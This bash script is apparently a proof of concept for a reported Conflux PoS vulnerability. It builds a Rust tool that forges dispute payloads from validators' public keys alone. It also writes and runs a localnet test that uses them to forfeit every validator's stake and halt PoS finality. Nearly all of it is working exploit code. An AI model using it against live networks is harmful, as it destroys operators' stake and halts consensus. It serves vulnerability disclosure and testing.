#!/usr/bin/env bash
# ============================================================================
# poc.sh — Conflux PoS Forged-Dispute Stake Forfeiture (Finding 1)
# 4-node localnet confirmation. Harness RACE7.
#
# Root cause of the RACE6 PHASE-2 failure (chain froze, dispute never landed):
#   After PHASE 1 the victim is a ZERO-POWER NON-MEMBER, but the sweep kept
#   (a) force-proposing on ALL 4 nodes including the zombie, (b) with a ~13
#   round window x 4 nodes = 50+ conflicting proposals per attempt, and
#   (c) force-voting the zombie's chosen proposal. Round elections got
#   contaminated, votes split across candidates, no QC ever formed -> the
#   block tree froze (tree_h stuck at 5, live_round stuck at 0 for 50
#   attempts) -> nothing could commit -> the dispute could not land.
#   This is a HARNESS artifact, not a protocol gate: validate_dispute
#   (pre-CIP-173) has no evidence-recency check and dispute_records is
#   per-address (term_state.rs), and the in-process PoC forfeited 6 victims
#   sequentially in one run.
#
# RACE7 fixes:
#   1. member-only targeting: sweep force_propose / force_vote ONLY on nodes
#      whose address is in pos_getCommittee().currentCommittee. Forfeited
#      nodes are never touched again.
#   2. one multi-victim sweep: all remaining dispute payloads ride in every
#      proposal (list param); automatic fallback to per-payload calls if the
#      RPC rejects lists.
#   3. narrow round window: tree_top+1,+2 UNION live-round +1,+2 (<=5 rounds
#      per attempt), replacing RACE6's h+1..h+10 window.
#   4. live-round hint from test_posGetChosenProposal over member nodes,
#      replacing the unreliable pos.log regex (which returned stale 0).
#   5. stall detection: tree top frozen for >=8 attempts -> 6s cooldown (the
#      pacemaker times out cleanly, injected poison at old rounds decays),
#      then resume with fresh parents.
#   6. payloads regenerated with the epoch AT SWEEP TIME (not setup time).
#   7. IMPACT 2 hardened: the halt-watch runs ONLY after the epoch actually
#      advanced past the forfeits (proves the chain was alive through the
#      boundary); PoW blocks mined during the watch are counted, so
#      "halted" means PoW continued while the PoS epoch froze — not a dead
#      harness. kept from RACE6: scope statement, clean attribution
#      (collaterality assert), forfeited=0 note, total_power as context only.
#
# Env: POC_PHASE2=0 -> skip halt phase (PHASE 1 + IMPACT 1 only)
# Usage: run from the repository root:  bash poc-RACE7.sh
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"

echo "=================================================================="
echo " Conflux PoS — FORGED-DISPUTE STAKE FORFEITURE (Finding 1)"
echo " harness RACE7 (member-only + multi-victim sweep + stall recovery)"
echo "=================================================================="

echo "[1/6] Toolchain..."
command -v cargo >/dev/null || { echo "ERROR: cargo missing"; exit 1; }
echo "    $(cargo --version)"

echo "[2/6] Building conflux + pos-genesis-tool..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -3
rm -rf "$ROOT_DIR/target"; ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"
test -x "$ROOT_DIR/target/release/pos-genesis-tool" || { echo "ERROR: pos-genesis-tool missing"; exit 1; }

echo "[3/6] Python environment..."
if [ ! -d .venv ]; then
    command -v uv >/dev/null || { echo "ERROR: install uv"; exit 1; }
    uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
echo "    $(python --version)"
if [ -f dev-support/requirements.txt ]; then
    if command -v uv >/dev/null; then
        uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
    else
        pip install -r dev-support/requirements.txt
    fi
fi

echo "[4/6] Rust helper..."
mkdir -p "$ROOT_DIR/tools/dispute_payload_gen/src"
cat > "$ROOT_DIR/tools/dispute_payload_gen/Cargo.toml" <<'CARGO_EOF'
[package]
name = "dispute_payload_gen"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
CARGO_EOF

cat > "$ROOT_DIR/tools/dispute_payload_gen/src/main.rs" <<'RUST_EOF'
//! Forged NIL-block Dispute payload (JSON) + the victim's 32-byte PoS address.
//! Two NIL blocks, same epoch/round, DIFFERENT round-0 QC payloads.
//! Round-0 QCs verify no signatures; no victim key material is used.
use consensus_types::{block::Block, quorum_cert::QuorumCert, vote_data::VoteData};
use diem_crypto::{hash::{CryptoHash, HashValue}, ValidCryptoMaterialStringExt};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn round0_qc(epoch: u64, tag: u8) -> QuorumCert {
    let bi = BlockInfo::new(epoch, 0, HashValue::new([tag; 32]), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() != 5 { eprintln!("Usage: {} <bls> <vrf> <epoch> <round>", a[0]); std::process::exit(1); }
    let bls = ConsensusPublicKey::from_encoded_string(a[1].trim_start_matches("0x")).expect("bls");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(a[2].trim_start_matches("0x")).expect("vrf");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");

    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;
    let na = Block::new_nil(round, round0_qc(epoch, 0x11));
    let nb = Block::new_nil(round, round0_qc(epoch, 0x22));
    let payload = TransactionPayload::Dispute(DisputePayload {
        address: addr, bls_pub_key: bls, vrf_pub_key: vrf,
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(&na).unwrap(), bcs::to_bytes(&nb).unwrap())),
    });
    let mut h = String::from("0x");
    for b in addr.as_ref() { h.push_str(&format!("{:02x}", b)); }
    println!("{}", serde_json::json!({ "address": h, "payload": payload }));
}
RUST_EOF
( cd "$ROOT_DIR/tools/dispute_payload_gen" && cargo build --release 2>&1 | tail -3 )

echo "[5/6] Python test (RACE7)..."
cat > "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" <<'PY'
"""
LOCALNET CONFIRMATION — Finding 1: forged-dispute stake forfeiture.

SCOPE
  Authorization gates (mempool admission, proposal packing, execution) are
  proven by the in-process Rust PoC, which also carries the CIP-173 negative
  control. THIS run proves the same payload lands and commits in a real
  4-node network. Delivery uses test_posForcePropose: submission channel only.

ROUND TARGETING (RACE7)
  Sweep ONLY current committee members, narrow window around tree top and the
  live pacemaker round, multi-victim payloads in one proposal, stall cooldown.
  RACE6 stalled because the forfeited (zero-power) node kept receiving
  force_propose with a 13-round window; elections were contaminated and no QC
  formed, so nothing committed.
"""
import os, re, json, subprocess, time, datetime, pytest
from integration_tests.test_framework.framework_templates import DefaultPoSFramework
from integration_tests.test_framework.util import wait_until, connect_sample_nodes, sync_blocks
from integration_tests.test_framework.mininode import start_p2p_connection

HARNESS = "RACE7 (member-only + multi-victim sweep + stall recovery)"
PHASE2 = os.environ.get("POC_PHASE2", "1") == "1"
STALL_PATIENCE = 8      # consecutive attempts without tree-top growth
COOLDOWN_S = 6.0        # let timeouts advance the pacemaker cleanly
MAX_ATTEMPTS = 60


class DisputeForfeitPoC(DefaultPoSFramework):
    def set_test_params(self):
        super().set_test_params()

    def setup_network(self):
        self.setup_nodes()
        connect_sample_nodes(self.nodes, self.log)
        sync_blocks(self.nodes)
        start_p2p_connection(self.nodes)


@pytest.fixture(scope="module")
def framework_class():
    return DisputeForfeitPoC


def gen(bls, vrf, epoch, rnd):
    root = os.environ["ROOT_DIR"]
    tool = next((c for c in (
        os.path.join(root, "build", "release", "dispute_payload_gen"),
        os.path.join(root, "tools", "dispute_payload_gen", "target", "release", "dispute_payload_gen"),
    ) if os.path.exists(c)), None)
    assert tool, "dispute_payload_gen binary not found"
    out = subprocess.run([tool, bls, vrf, str(epoch), str(rnd)],
                         capture_output=True, text=True, check=True)
    return json.loads(out.stdout.strip())


def test_dispute_forfeit_poc(network):
    client, nodes = network.client, network.nodes
    node0 = nodes[0]

    def banner(s):
        print("\n" + "=" * 78 + f"\n{s}\n" + "=" * 78, flush=True)

    banner(f"FINDING 1 — 4-node localnet confirmation\nharness: {HARNESS}")
    print("SCOPE: gates proven in-process (with CIP-173 control); this run proves")
    print("       live landing/commit. Delivery = test hook (channel only).", flush=True)

    client.generate_empty_blocks(60)
    wait_until(lambda: int(client.pos_status()["epoch"], 0) >= 2, timeout=180)

    raw = json.load(open(os.path.join(network.options.tmpdir, "initial_nodes.json")))
    infos = raw["initial_nodes"] if isinstance(raw, dict) else raw
    epoch = int(client.pos_status()["epoch"], 0)
    victims = []
    for i, v in enumerate(infos):
        g = gen(v["bls_key"], v["vrf_key"], epoch, 2)
        victims.append({"i": i, "addr": g["address"], "payload": g["payload"],
                        "bls_key": v["bls_key"], "vrf_key": v["vrf_key"]})
    print(f"\nregistered validators: {len(victims)}", flush=True)

    def acct(a): return client.pos_get_account(a)["status"]
    def avail(a): return int(acct(a)["availableVotes"], 0)
    def snapshot(): return {v["addr"]: acct(v["addr"]) for v in victims}

    def show(tag, snap):
        print(f"\n  {tag}")
        for v in victims:
            s = snap[v["addr"]]
            print(f"    node{v['i']} {v['addr'][:18]}.. "
                  f"available={int(s['availableVotes'],0):<6} locked={int(s['locked'],0):<6} "
                  f"unlocked={int(s['unlocked'],0):<6} forfeited={int(s['forfeited'],0)}")

    def committee():
        try: return node0.pos_getCommittee()["currentCommittee"]
        except Exception as e:
            print(f"    (committee query failed: {e})"); return None

    def chosen(n):
        try: return n.test_posGetChosenProposal()
        except Exception: return None

    def committee_member_addrs():
        ca = committee()
        if not ca:
            return set()
        return {n["address"].replace("0x", "").lower() for n in ca["nodes"]}

    def member_nodes():
        addrs = committee_member_addrs()
        ms = [nodes[v["i"]] for v in victims
              if v["addr"].replace("0x", "").lower() in addrs]
        if ms:
            return ms
        print("    (committee unknown -> sweeping all nodes as fallback)")
        return list(nodes)

    def live_round_hint():
        """Live pacemaker round, approximated by the chosen proposal round of
        member nodes (replaces RACE6's pos.log regex, which read stale 0)."""
        rs = []
        for n in member_nodes():
            c = chosen(n)
            if isinstance(c, dict) and "round" in c:
                rs.append(int(c["round"], 16))
        return max(rs) if rs else None

    banner("BEFORE EXPLOIT — all four validators")
    before = snapshot(); show("accounts:", before)
    cb = committee(); power_before = int(cb["totalVotingPower"], 0)
    print(f"\n  committee members={len(cb['nodes'])} total_power={power_before}")
    v0 = victims[0]
    assert avail(v0["addr"]) > 0

    def sweep(plist, label, max_attempts=MAX_ATTEMPTS):
        """Forfeit every victim in plist in ONE sweep: all payloads ride in
        every force-proposed proposal (the RPC takes a list)."""
        ok = err = 0
        samples = []
        multi = {"on": True}

        def shoot(n, r, parent):
            nonlocal ok, err
            if multi["on"]:
                try:
                    n.test_posForcePropose(hex(r), parent,
                                           [p["payload"] for p in plist])
                    ok += 1
                    return
                except Exception as e:
                    multi["on"] = False
                    print(f"    (multi-payload rejected -> per-payload mode: "
                          f"{type(e).__name__}: {e})", flush=True)
            for p in plist:
                try:
                    n.test_posForcePropose(hex(r), parent, [p["payload"]])
                    ok += 1
                except Exception as e:
                    err += 1
                    if len(samples) < 5:
                        samples.append(f"node{n.index} r={r}: {type(e).__name__}: {e}")

        # fresh evidence at the CURRENT epoch (not the setup-time epoch)
        cur_epoch = int(client.pos_status()["epoch"], 0)
        for p in plist:
            g = gen(p["bls_key"], p["vrf_key"], cur_epoch, 2)
            p["payload"] = g["payload"]

        prev_top = None
        stall = 0
        cooldowns = 0
        for attempt in range(max_attempts):
            blocks = client.pos_get_consensus_blocks()
            by_round = {}
            if isinstance(blocks, list):
                for x in blocks:
                    if isinstance(x, dict) and "hash" in x and "round" in x:
                        by_round[int(x["round"], 16)] = x["hash"]
            mems = member_nodes()
            for n in mems:
                c = chosen(n)
                if isinstance(c, dict) and "hash" in c and "round" in c:
                    by_round.setdefault(int(c["round"], 16), c["hash"])
            if not by_round:
                print(f"  FATAL: no parent blocks; raw={blocks}")
                pytest.fail("cannot derive any parent block")

            h = max(by_round)
            parent = by_round[h]          # highest block = HQC holder
            lr = live_round_hint()
            targets = {h + 1, h + 2}      # tree-lagging fallback
            if lr:
                targets |= {lr, lr + 1, lr + 2}   # live-round window
            targets = sorted(r for r in targets if r > 0)

            if attempt == 0:
                print(f"  {label}: members={[n.index for n in mems]} "
                      f"tree_top={h} live_hint={lr}")
                print(f"  parent={parent[:16]}.. targets={targets}", flush=True)

            for r in targets:
                for n in mems:
                    shoot(n, r, parent)

            # force-vote a MEMBER's chosen proposal, on member nodes only
            vc = None
            for n in mems:
                c = chosen(n)
                if isinstance(c, dict) and "hash" in c:
                    vc = c
                    break
            if vc:
                for n in mems:
                    try: n.test_posForceVoteProposal(vc["hash"])
                    except Exception: pass

            client.generate_empty_blocks(2)
            if all(avail(p["addr"]) == 0 for p in plist):
                return True, ok, err, samples, attempt + 1

            top = max(by_round)
            if top == prev_top:
                stall += 1
                if stall >= STALL_PATIENCE:
                    cooldowns += 1
                    print(f"    stall: tree top frozen at round {top} for {stall} "
                          f"attempts -> cooldown {COOLDOWN_S}s (#{cooldowns})", flush=True)
                    time.sleep(COOLDOWN_S)
                    stall = 0
            else:
                stall = 0
                prev_top = top
            if (attempt + 1) % 10 == 0:
                print(f"    attempt {attempt+1}/{max_attempts} ok={ok} err={err} "
                      f"tree_top={top} live_hint={live_round_hint()} "
                      f"available={[avail(p['addr']) for p in plist]}", flush=True)
            time.sleep(0.1)
        return False, ok, err, samples, max_attempts

    banner("PHASE 1 — forged dispute against ONE validator (public keys only)")
    print(f"  victim = node{v0['i']} {v0['addr']}")
    print(f"  attack start UTC: {datetime.datetime.utcnow().isoformat()}", flush=True)
    landed, ok, err, samples, att = sweep([v0], "node0")
    print(f"\n  force_propose OK={ok} ERR={err}  attempts={att}")
    for s in samples: print(f"  ERR: {s}")
    print("  NOTE: retries may differ by timestamp — a proposer-side artifact of")
    print("        the debug hook. The victim signs nothing; evidence is fabricated.")
    assert landed, "dispute never committed — read OK/ERR and members/targets above"
    print(f"  dispute COMMITTED at attempt {att}", flush=True)

    banner("AFTER PHASE 1 — clean attribution check")
    after1 = snapshot(); show("accounts:", after1)
    print("\n  NOTE: forfeited() is still 0 here; it grows only at withdrawal")
    print("        maturity. The forfeit shows as availableVotes=0 plus")
    print("        exempt_from_forfeit being set (in-process PoC STEP 4).", flush=True)
    assert avail(v0["addr"]) == 0
    for v in victims[1:]:
        assert int(after1[v["addr"]]["availableVotes"], 0) == \
               int(before[v["addr"]]["availableVotes"], 0), \
               f"collateral change on node{v['i']} — attribution not clean"
    print("\n  attribution: ONLY the targeted validator changed. Clean.", flush=True)

    banner("IMPACT 1 — victim excluded from the next-term committee")
    ep0 = int(client.pos_status()["epoch"], 0)
    print(f"  epoch={ep0}; terms advance by PoS ROUNDS, not PoW blocks. Polling...", flush=True)
    advanced = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(20); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > ep0:
            advanced = True; break
    assert advanced, "PoS term did not advance within 300s"
    print(f"  epoch advanced -> {int(client.pos_status()['epoch'],0)}", flush=True)
    time.sleep(3)
    ca = committee(); assert ca is not None
    print(f"  committee members={len(ca['nodes'])} total_power={int(ca['totalVotingPower'],0)}")
    for nd in ca["nodes"]: print(f"    {json.dumps(nd)}")
    present = v0["addr"].replace("0x", "").lower() in json.dumps(ca).lower()
    print(f"\n  victim present in committee: {present}")
    print("  (total_power is context only; committee size varies between terms")
    print("   for unrelated reasons, so it is NOT the attribution assertion.)", flush=True)
    assert not present, "victim re-elected despite forfeit"
    print("\n  IMPACT 1 CONFIRMED: availableVotes=0 -> excluded from next term.", flush=True)

    if not PHASE2:
        banner("RESULT"); print("  Phase 1 complete. POC_PHASE2=1 adds halt.\n", flush=True); return

    banner("PHASE 2 — dispute the REMAINING validators in ONE sweep, then observe HALT")
    rest = victims[1:]
    l2, ok2, err2, s2, a2 = sweep(rest, "node1-3")
    print(f"\n  force_propose OK={ok2} ERR={err2}  attempts={a2}", flush=True)
    for s in s2: print(f"    ERR: {s}")
    assert l2, "disputes against the remaining validators never committed"
    print("  disputes against node1-3 COMMITTED", flush=True)
    after2 = snapshot(); show("accounts after all disputes:", after2)
    assert all(avail(v["addr"]) == 0 for v in victims)

    banner("IMPACT 2 — terminal state: empty committee at the boundary -> PoS halt")
    epA = int(client.pos_status()["epoch"], 0)
    print(f"  all validators forfeited mid-epoch {epA}. The epoch's verifier is")
    print("  cached, so the chain must still commit until the term boundary.")
    print("  LIVENESS PRECONDITION: the epoch must actually advance past the")
    print("  forfeits. If it does not, the run is a harness artifact and no halt")
    print("  claim is made (a frozen epoch alone proves nothing).", flush=True)
    moved = False; deadline = time.time() + 300
    while time.time() < deadline:
        client.generate_empty_blocks(10); time.sleep(2)
        if int(client.pos_status()["epoch"], 0) > epA:
            moved = True; break
    assert moved, ("epoch never advanced after the forfeits — chain was already "
                   "stalled by the harness; halt-watch would be meaningless")
    epB = int(client.pos_status()["epoch"], 0)
    print(f"  boundary reached: epoch {epA} -> {epB}", flush=True)
    ca2 = committee()
    if ca2:
        print(f"  committee at epoch {epB}: members={len(ca2['nodes'])} "
              f"total_power={int(ca2['totalVotingPower'],0)}")
        for nd in ca2["nodes"]: print(f"    {json.dumps(nd)}")
    empty = ca2 is not None and (len(ca2["nodes"]) == 0
                                 or int(ca2["totalVotingPower"], 0) == 0)
    print(f"  empty/zero-power committee at the boundary: {empty}")
    print(f"  halt watch: PoW keeps mining; PoS epoch must freeze at {epB} for 45s...", flush=True)
    mined = 0
    t_end = time.time() + 45
    while time.time() < t_end:
        client.generate_empty_blocks(5)
        mined += 5
        time.sleep(3)
    epC = int(client.pos_status()["epoch"], 0)
    print(f"  PoW mined {mined} empty blocks during the watch; "
          f"PoS epoch after watch = {epC}", flush=True)
    halted = (epC == epB)
    print(f"  halted = {halted}", flush=True)
    assert halted, (f"PoS advanced past the boundary ({epB} -> {epC}) despite "
                    "the forfeited committee — committee contents printed above")
    if empty:
        print("  CONFIRMED: boundary elected an empty/zero-power committee ->")
        print("  no QC possible -> PoS finality halted while PoW keeps producing.")
    else:
        print("  halt observed; committee query unavailable/unclear at the boundary.")
    print("\n  Boundary note: PoS unlock signal suppressed (in-process PoC STEP 4).")
    print("  PoW-contract fund effects are out of scope here.\n", flush=True)

    banner("RESULT")
    print("  Phase 1: one validator forfeited; only it changed; excluded next term.")
    print("  Phase 2: remaining validators forfeited in one sweep; terminal state above.")
    print("  All four: availableVotes 2000 -> 0 via forged NIL-block disputes.\n", flush=True)
PY

if grep -q "Stopping honest proposing" "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py"; then
    echo "ERROR: old harness detected"; exit 1
fi
echo "    Test created"

echo "[6/6] Running (PHASE2=${POC_PHASE2:-1})..."
set +e
pytest -v -s "$ROOT_DIR/integration_tests/tests/test_dispute_forfeit_poc.py" \
    --tb=short --conflux-nocleanup 2>&1 | tee "$OUT/localnet.txt"
RC=${PIPESTATUS[0]}
set -e
echo ""; echo "exit=$RC   log: $OUT/localnet.txt"
exit "$RC"
